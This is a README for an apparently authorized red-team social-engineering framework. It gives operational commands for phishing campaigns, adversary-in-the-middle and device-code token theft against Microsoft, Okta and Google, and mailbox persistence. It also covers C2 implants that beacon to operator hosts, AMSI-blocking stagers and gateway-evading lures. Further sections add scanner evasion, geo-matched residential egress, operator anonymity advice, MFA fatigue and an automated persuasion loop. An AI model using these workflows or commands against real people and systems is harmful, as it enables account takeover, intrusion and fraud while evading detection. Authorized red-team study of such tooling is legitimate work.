# SEF — Social Engineering Framework

An offline-first framework for **authorized** red-team / social-engineering
engagements: recon, targeting, pretext delivery, credential & AiTM capture,
scoped implant C2, and evidence-based reporting — all gated by a signed
rules-of-engagement (RoE) file.

Every live action (sending mail, serving capture pages against a target,
running the proxy, issuing implant tasks) checks the scope file first.
Out-of-scope domains, hosts, channels, windows and recipient counts are
refused and audit-logged, not warned about.

```
recon ──► people/assets ──► scoring/org-graph ──► pretext campaign ──► landing / AiTM
                                                                          │
C2 (HTTPS + DNS fallback) ◄── lure artefacts (HTA/LNK/ISO/PDF) ◄──────────┘
        │
        └────────────► report (HTML/JSON/graph, passwords redacted)
```

## Install

```bash
python -m pip install -e .
# or just run from the checkout:  python -m segf --help
```

Deps: `cryptography`, `jinja2`, `requests` (Python ≥ 3.11). State lives in
`~/.segf/segf.db` (override with `--db` or `SEF_HOME`).

Global options go **before** the subcommand:

```bash
segf --db ~/.segf/segf.db --scope roe.json <command> ...
```

## Quick start (lab, everything on loopback)

```bash
segf --scope examples/scope.example.json scope-show
segf --scope examples/scope.example.json engage-create
segf --scope examples/scope.example.json recon import-csv examples/people.example.csv
segf --scope examples/scope.example.json score --top 10
segf --scope examples/scope.example.json campaign create wave1 --pretext it-mfa-reenroll

# preview drafts (no mail leaves the host)
segf --scope examples/scope.example.json phish preview wave1 --out-dir drafts/ --limit 5
segf --scope examples/scope.example.json phish send wave1 --base-url http://127.0.0.1:8080 --limit 2   # dry-run

# serve capture pages, then click a tracking link and submit the form
segf --db ~/.segf/segf.db landing-serve --campaign wave1 --host 127.0.0.1 --port 8080

segf --db ~/.segf/segf.db report --engagement ACME-RT-2026-014 --out report.html --graph-dir graph/
```

## Modules

| Area | Code | What it does |
|---|---|---|
| RoE gates | `segf/scope.py` | Mandatory fields, engagement window, contact hours, allowed/denied domains, hosts, CIDRs, channels, recipient & rate caps, `--authorization` re-type for live sends |
| Recon | `segf/recon/collect.py` | DNS inventory, certificate-transparency subdomains (crt.sh), RFC-1035 resolver, SPF/DMARC/DKIM posture + spoof score, site scraping, GitHub org/commit harvesting, robots/sitemap/RDAP/Wayback, email-pattern inference |
| Mailbox intel | `segf/recon/emailintel.py` | Catch-all detection first, then rate-limited RCPT verification per provider pacing; pattern discovery with a few confirmed probes |
| Targeting | `segf/recon/graph.py` | Role/dept/seniority/reachability scoring, crown-jewel mapping, manager-graph paths, DOT/Mermaid export |
| Pretexts | `segf/pretext/` | 10 stock pretexts (MFA re-enrollment, VPN cert, doc share, payroll, BEC remittance, HR policy, calendar, vishing script, smishing, USB), per-token variant assignment, personalisation, spam lint, optional LLM rewrite via any OpenAI-compatible endpoint (`SEGF_LLM_BASE`) |
| Delivery | `segf/phish/sender.py` | Per-recipient tokens, HTML+text MIME, tracking pixel, DMARC-aligned DKIM signing (sender-domain preflight via `segf mail-check`), authenticated SMTP relay (587/STARTTLS, password via env) or direct-to-MX delivery, token-bucket rate limit + jitter, dry-run default |
| Capture | `segf/phish/landing.py` + templates | Login clone and blurred document-preview flow; open/click/credential events per person; awareness (education redirect) or relay mode |
| AiTM | `segf/aitm/proxy.py` | Multi-host reverse proxy to the real IdP (`--upstream-map` per public host for M365/Okta/Google hops, wildcard LE certs or Caddy `--behind-proxy`): rewrites redirects/cookies/bodies, binds per-victim session jars via entry-token links (NAT-safe), captures bodies + session cookies, replays a captured session against the IdP to prove impact |
| C2 | `segf/c2/` | PSK bootstrap → per-session AES-256-GCM frames with sequence/AA​D replay binding, jittered beacon (`--once` for testing, kill date, sleep/jitter/sysinfo commands), Native PowerShell 5.1 implant (`segf beacon-ps`, protocol v2 AES-CBC+HMAC auto-detected per frame) and Python beacon (AES-256-GCM), system-proxy egress, browser UA, download/upload/ps/persist tasks, HTTPS tasking with dispatched-task retry, fragmented DNS TXT tunnel fallback (multi-query reassembly, authoritative server + client) |
| Lures | `segf/lures/gen.py` | PowerShell stagers (TLS 1.2, optional AMSI block) / VBS, HTA, WSF polyglot, COM-generated LNK, hand-built ISO9660 image, HTML-smuggling single-file dropper, minimal PDF decoy, optional baked-in PowerShell beacon — bundled per engagement, hostable via `segf lures serve` |
| Infra | `segf/infra/provision.py` | Generates lookalike-domain DNS zone (SPF/DKIM/DMARC-reject/CAA), Caddy vhosts with automatic Let's Encrypt (or certbot via `infra certify`), full VPS deployment kit (`infra deploy`: Caddyfile + systemd units + install/teardown scripts), health checks. Still never registers domains or calls cloud APIs — that step stays with the operator holding the RoE |
| Report | `segf/report/report.py` | Funnel metrics, findings with remediation, org model, C2 evidence, full audit timeline; passwords reduced to a digest prefix |

## Real-world deployment (VPS + real IdPs)

The lab quick-start above is for loopback rehearsal. A live engagement runs
the same code on an operator VPS in front of the real identity provider:

```
                          clients (browsers / mail gateways)
                                    |
        DNS: lookalike zone (SPF/DKIM/DMARC)          LE certs (Caddy ACME)
                                    |
   login.<lookalike> --443--> Caddy --+--> landing   127.0.0.1:8080  (--trust-proxy, --block-scanners, --idp microsoft|okta|google)
   signin.<lookalike> -443--> Caddy --+--> AiTM      127.0.0.1:8443  (--behind-proxy --trust-proxy --upstream-map ...)
   cdn.<lookalike> ----443--> Caddy --+--> C2 HTTPS  127.0.0.1:9443  (--trust-proxy)
   t.<lookalike> ------53/udp--------> DNS tunnel (authoritative, delegated NS)
                                    |
                        AiTM --upstream-map--> login.microsoftonline.com
                                               account.activedirectory.windowsazure.com
                                               login.live.com   (per-host mapping, wildcard LE cert)
```

1. **Register the lookalike domain, publish DNS.** `segf infra plan <domain>
   --ip <vps-ip>` emits the zone (A/MX/SPF/DKIM/DMARC p=reject/CAA/NS).
   Warming tip: publish http(s) content on the apex/www before the send wave.
2. **Generate the deployment kit.** `segf infra deploy <domain> --out-dir deploy
   --landing-domain ... --aitm-domain ... --c2-domain ... --campaign ...`
   writes a Caddyfile (automatic Let's Encrypt), systemd units, install.sh and
   teardown.sh. Run install.sh on the VPS; units keep backends behind Caddy
   with real client IPs (X-Forwarded-For) and per-victim capture keys.
   Alternative without Caddy: `segf infra certify <domain> --email ...`
   (certbot) and `--cert auto:<domain>` on each service.
3. **Mail that authenticates.** Sender domain is operator-owned and separate
   from the target and landing domains. `segf mail-check <sender-domain>
   --selector s1` verifies SPF/DKIM/DMARC alignment before you send;
   `phish send --live --sender-domain <domain> --dkim-key ... --smtp-host
   <relay> --smtp-port 587 --smtp-security starttls --smtp-password-env
   SEGF_SMTP_PASS --strict-mail` signs with aligned DKIM and refuses
   unaligned From/DKIM pairs. No relay account? `--direct-mx` delivers
   straight to recipient MX:25.
4. **AiTM against real IdPs (M365 / Okta / Google).** IdPs hop between hosts,
   so map each public host to its upstream:
   `segf --scope roe.json aitm serve --upstream https://login.microsoftonline.com
   --upstream-map "login.<lk>=https://login.microsoftonline.com,sts.<lk>=https://account.activedirectory.windowsazure.com"
   --public-base https://login.<lk> --campaign <name> --behind-proxy
   --trust-proxy --authorization <ref>`.
   Email links point at `https://signin.<lk>/t/<token>`; the entry binds the
   victim token so session jars stay per-person behind corporate NAT.
   The real IdP hosts must be listed in the RoE `allowed_hosts` (see
   `examples/scope.real.template.json`) — the proxy refuses unlisted upstreams.
5. **Implants that run on real Windows.** `segf beacon-ps --url
   https://cdn.<lk> --psk-env SEGF_C2_PSK --out beacon.ps1` builds a native
   PowerShell 5.1 implant (no Python on target): AES-CBC+HMAC v2 frames,
   system-comproxy egress with the user's credentials, browser UA, jittered
   sleep, kill date. Host beacon.ps1 on the VPS (`segf lures serve --dir
   bundle`) and point a generic cradle at it, or bake it into the lure bundle
   (`segf lures build ... --psk-env SEGF_C2_PSK --c2-url https://cdn.<lk>`).
   Tasks: any `cmd` line, `sysinfo`, `sleep N`, `jitter N`,
   `download <url> <path>`, `upload <path>`, `ps <b64-utf16le>`,
   `persist on|off` (scheduled task; only when the RoE allows persistence).
   The Python beacon remains for lab/Linux hosts and DNS-only egress.
6. **Lures that survive gateways.** Bundle now includes HTA, WSF polyglot,
   COM LNK (`<title>.pdf.lnk` — displays as a PDF with extension hiding),
   ISO9660 image, PDF decoy, PowerShell beacon and an optional single-file
   HTML smuggle (`--html-smuggle`) that reconstructs the ISO in-browser from
   base64 — the gateway sees one benign .html attachment.

Scanner hygiene: `landing-serve --block-scanners` answers mail-gateway
pre-click scanners (Proofpoint/Mimecast/urlscan/bots) with a benign 404 so
tokens and click metrics stay human-only.

## Token-first operations (1.2) — device code, consent, post-capture

Passwords are the least useful loot on a modern tenant; **tokens are the
currency**. 1.2 adds the three token-first paths plus the automation that
turns one captured grant into measured organizational impact. All of it stays
behind the same RoE gate (authorization reference, engagement window,
forbidden-action categories, per-action scope checks).

### Device-code phishing (no lookalike domain required)

The victim signs in on the **genuine** IdP page (`microsoft.com/devicelogin`,
`google.com/device`, `<tenant>.okta.com/activate`) with full MFA — including
number matching — and enters your code. Your poller receives access +
refresh tokens; the refresh token survives a password reset.

```
segf --scope roe.json devicecode start --campaign wave1 --preset office \
     --authorization <ref>            # or --client-id <your app>
# deliver: pretext device-multifactor mail (per-target codes are injected
# automatically) and/or landing --theme device (shows the bound code)
segf --scope roe.json devicecode poll --campaign wave1 --authorization <ref> \
     [--playbook impact-proof --playbook-live]
segf --scope roe.json oauth tokens --campaign wave1      # redacted inventory
segf --scope roe.json oauth refresh --token-id 3 --authorization <ref>
segf --scope roe.json oauth revoke  --token-id 3 --authorization <ref>   # teardown
```

First-party preset ships for Microsoft Office; register your own app with
`segf oauth app-manifest` (import in the Entra portal, multi-tenant audience,
native-client redirect URI). Google device flow needs a *TVs and limited
input devices* OAuth client (`--client-secret-env`); Okta needs a native app
with Device Authorization + Refresh Token grants (`--okta-domain`).

### Illicit consent grants

Operator-registered app + PKCE; the victim clicks **Accept** on the real
consent screen. `segf oauth consent-link --client-id ... --callback-base
https://login.<lk>` binds a flow to a campaign target token; the redirect
lands on the landing server's `/oauth/callback`, which redeems the code and
stores the grant. Manual paste-back (`--flow-id` omitted, nativeclient
redirect) is supported via `oauth consent-redeem`.

### Post-capture automation (`tokenops`)

Playbooks run with the victim's own delegated token (Graph/Gmail), refresh
first, every step scope-gated and recorded as evidence:

```
segf --scope roe.json tokenops run --token-id 3 --playbook mailbox-persistence \
     --authorization <ref> --live --set steps.2.subject_contains=invoice
segf --scope roe.json tokenops deliver --token-id 3 --via calendar \
     --to exec@client.example --subject "Budget sync" ...
```

Builtin playbooks: `impact-proof` (whoami + mailbox snapshot),
`mailbox-persistence` (inbox hide-rule), `lateral-mail` (direct mail +
calendar invite from the real mailbox), `teams-lateral` (Teams chat).
Steps support `{steps.<name>.<idx>.<field>}` references (e.g. replying
inside a real thread) and `--set` overrides. Dry-run is the default and
makes no network calls. Teams delivery needs a `Chat.ReadWrite`-capable
grant; calendar/mail need the corresponding delegated scopes at consent time.

### Harder AiTM: phishlets + geo-matched egress

`aitm serve --phishlet microsoft|okta|google` loads per-IdP sub-filters
(escaped-origin JSON rewriting) and token extractors (ESTSAUTH cookies,
Okta `sessionToken`, Google session cookies, body access tokens) into
captures and per-victim jars. `--egress-proxy` (or `SEGF_EGRESS_PROXY`)
tunnels AiTM/Graph/token traffic through an operator residential proxy
template — `{country}`/`{city}` from recon geo, `{session}` sticky per
victim — so sessions originate in the victim's geography instead of your VPS.

### Delivery that misses the scanner

- **ClickFix** — `landing-serve --theme clickfix --clickfix-command <cradle>`
  or `segf lures clickfix` (standalone page; Windows Run / macOS Spotlight
  instructions, clipboard copy on the fake CAPTCHA click). Per-target
  `{token}` substitution supported.
- **Quishing** — `segf lures quish --url <landing> --out doc.pdf` (QR drawn
  as PDF vectors) or HTML; phones sit outside gateway URL rewriting.
- **BitB** — `landing-serve --theme bitb --bitb-url <real IdP URL>` renders
  a pixel-faithful fake browser window around the capture form.
- **Domain aging** — set `"min_infra_age_days": 14` in the RoE and live sends
  refuse landing/sender domains younger than that (RDAP); `infra health
  --min-age-days 14` reports the same check.

### Compiled implant + fatigue

`segf beacon-cs --url ... --psk-env SEGF_C2_PSK --out beacon.cs --exe beacon.exe`
builds a native C#/.NET implant (csc or dotnet SDK): same v2 protocol and
task set as the PowerShell beacon (`cmd`, `sysinfo`, `download`, `upload`,
`ps`, `persist`, `sleep`, `jitter`), state persisted beside the exe, no
interpreter on target. `segf fatigue run --target-token ... --okta-domain ...`
runs MFA push-fatigue cycles against Okta tenants without number matching
(Entra has no equivalent API trigger — AiTM/device-code are the Entra paths).

Reports gain a Critical finding per OAuth-token campaign
("refresh grant survives password reset") with revoke-consent remediation,
and token evidence is redacted to lengths + SHA-256 prefixes like every
other secret.

## Autonomous operations (1.3) — closed-loop threads

1.3 pivots the framework from operator-driven campaigns to an **event-driven,
stateful loop** (`segf/autonomy/`), still entirely inside the RoE: the
orchestrator cannot send outside the window, contact hours, authorized
channels or forbidden-action list, and every outbound touch passes a
pre-dispatch critic. Generation is planner-bound and templated — autonomy
means the observe→plan→act→evaluate cycle runs itself, not that a model
free-associates at targets.

```
segf autonomy suggest --top 10                     # trust-graph entry points
segf autonomy ingest-osint --domain client.example --github-org client   # collectors -> entity-resolved store (cron it)
segf --scope roe.json autonomy init-thread --campaign wave1 \
     --email vic@client.example --objective device_code --context "vendor migration"
segf --scope roe.json autonomy run --live --authorization <ref> \
     --smtp-host relay.example --smtp-port 587 --smtp-security starttls --smtp-password-env SEGF_SMTP_PASS \
     --imap-host imap.example --imap-user ops@... --imap-password-env SEGF_IMAP_PASS \
     --device-client-id <id> --cycles 500 --interval 300
segf --scope roe.json autonomy status              # thread states/scores
segf --scope roe.json autonomy thread --id 1       # facts ledger, touches, events
segf --scope roe.json autonomy inject --thread 1 --text "Sounds good, thanks"   # simulated/bridged reply
segf --scope roe.json autonomy abort --thread 1 --reason "persona burned"
```

How the loop works:

- **Ingestion & entity resolution** — `ingest-osint` runs the existing
  collectors (DNS, crt.sh, site scrape, GitHub commits) into the store;
  people upsert by email, so duplicates across sources merge. Trust-graph
  ranking (`suggest`, existing `recon/graph.py`) scores entry points and
  maps crown-jewel paths; the planner turns the pick into a thread.
- **Persuasion FSM** — `RECON → RAPPORT → CONTEXT_PRIMER → REQUEST →
  VERIFICATION_BYPASS → HANDOFF / ABORT`. Transitions need concrete
  evidence (a delivered primer, a classified reply, measured
  compliance/skepticism); skepticism spikes detour to a deferral touch,
  hostility aborts. The terminal payload (device-code/code link, consent
  URL, or landing link) is minted only in HANDOFF.
- **Dual-layer memory** — long-term: people/assets/graph in the engagement
  DB. Episodic: per-thread committed-fact ledger (`autonomy_facts`) +
  touch/event history. Every checkable claim an outbound message makes is
  committed before use and cross-checked at generation; inbound claims
  that contradict the ledger bump skepticism.
- **Critic** — every touch is audited pre-dispatch: OpSec leaks block,
  spam-score overload blocks, uncommitted amounts/tickets/dates/names and
  tone drift warn. Three blocks burn the persona.
- **Channel bus** — one interface (`send`/`poll`) over email (SMTP send +
  IMAP poll, DMARC-aligned), Teams via captured Graph token, generic chat
  webhooks (Slack/WhatsApp bridges), a voice-script driver (renders the
  cloned-voice call script; a human places the call), and a simulator
  driver for lab runs (`--simulate replies.json`). Scheduling is
  timezone-aware (per-person meta `tz`/`tz_offset`, else RoE hours) with
  jitter and minimum inter-touch intervals.
- **Watchdog** — hostility spikes abort active threads (persona burn,
  scheduled touches cancelled); hard-bounce spikes double the minimum
  interval. Blast-radius containment is automatic, not operator-dependent.

Honest limits (unchanged bottlenecks): the classifier is a transparent
heuristic, not an LLM judge; voice/video is script-rendering only — no
telephony, no real-time dialogue, so out-of-band knowledge checks remain
an operator-in-the-loop problem; chat inbound depends on your webhook/
IMAP bridge (`autonomy inject` is the manual seam); and infrastructure
provisioning (aged domains, numbers, residential egress) stays an
operator checklist the planner emits — the framework still never
registers accounts or buys numbers.

## Identity separation (operator OpSec)

The framework is designed so live traffic does not carry operator identity:

- **No framework-branded artifacts on the wire or endpoint:** binding cookies
  use neutral names (`vid`/`vt`) and are stripped before anything is forwarded
  to the real IdP; persistence installs as a `SessionSync` scheduled task;
  DKIM selectors default to `s1`; SMTP HELO is the sender domain (never the
  operator hostname); HTTP servers answer as `nginx` with no Python version.
- **Egress discipline:** live commands warn when `SEGF_EGRESS_PROXY` is unset.
  Run landing/AiTM/C2 from the VPS kit (Caddy front), route TokenOps/AiTM/recon
  HTTP through the residential egress template, and send mail via the aligned
  relay or direct-to-MX from the VPS — never from a personal connection.
- **Residuals you own:** DNS lookups go to public resolvers (1.1.1.1 etc.), so
  your resolver sees the queried names; Let's Encrypt certificates land in
  CT logs under the lookalike domain (normal — CT is public for everyone);
  TLS/client fingerprints (JA3, HTTP/TLS stack quirks) can still characterize
  tooling even when IPs don't identify you; and IdP-side logs will always show
  *that* an attack happened — separation protects *who*, not *whether*.
- Keep the engagement DB (`~/.segf/segf.db`, `0600`) and VPS credentials off
  personal accounts; the DB is the one place operator and target data meet.

Before pointing the framework at a real (authorized) target, provide the signed
scope file (see `examples/scope.real.template.json`: engagement, client,
authorizer, window, allowed domains/hosts incl. IdP hosts, channels,
`min_infra_age_days`) and confirm the VPS + egress setup — the framework
refuses every live action that doesn't pass that gate.

## Scope file

See `examples/scope.example.json` (lab) or `examples/scope.real.template.json` (live IdP hosts pre-listed for AiTM). Mandatory: `engagement`, `client`,
`authorized_by`, `authorization_ref`, `window.start/end`. Live mail also
requires `--authorization <authorization_ref>` exactly as written in the file.

## Safety model (by design)

- No scope file → no engagement, no import, no send, no proxy upstream.
- Denied hosts win over allowed globs; unknown domains fail closed.
- Campaigns cannot be re-sent once marked `sent`; create a new wave instead.
- Implant persistence is off by default and only installs on an explicit
  operator `persist on` task (check it against the RoE's forbidden actions);
  implants carry a bounded `--kill-hours` and execute only operator-issued
  commands; task output is capped and stored as evidence.
- Reports never contain plaintext passwords.

This is an authorized-testing tool: run it only against organisations and
systems you are contracted to test, within the signed RoE.

## Tests

```bash
python tests/test_smoke.py     # 158 checks, loopback only, temp DB (incl. live PS/C# beacon, fake-IdP device-code/consent, fake-Graph playbook, autonomous-loop simulator, identity-leak regressions, AiTM/DNS flows where the host allows)
```

Covers scope gates, import/scoring, DNS codec, DKIM, pretext rendering,
landing capture over HTTP, sender dry-run, C2 register→task→output loopback,
lure bundle + ISO structure, infra zone generation, and report redaction.

## Layout

```
segf/
  cli.py scope.py db.py util.py
  net/     dns.py smtp.py dkim.py web.py
  recon/   collect.py emailintel.py graph.py
  pretext/ engine.py library.json
  phish/   landing.py sender.py templates/
  aitm/    proxy.py
  c2/      protocol.py beacon.py server.py dnschannel.py
  lures/   gen.py
  infra/   provision.py
  report/  report.py
examples/  scope.example.json people.example.csv
tests/     test_smoke.py
```
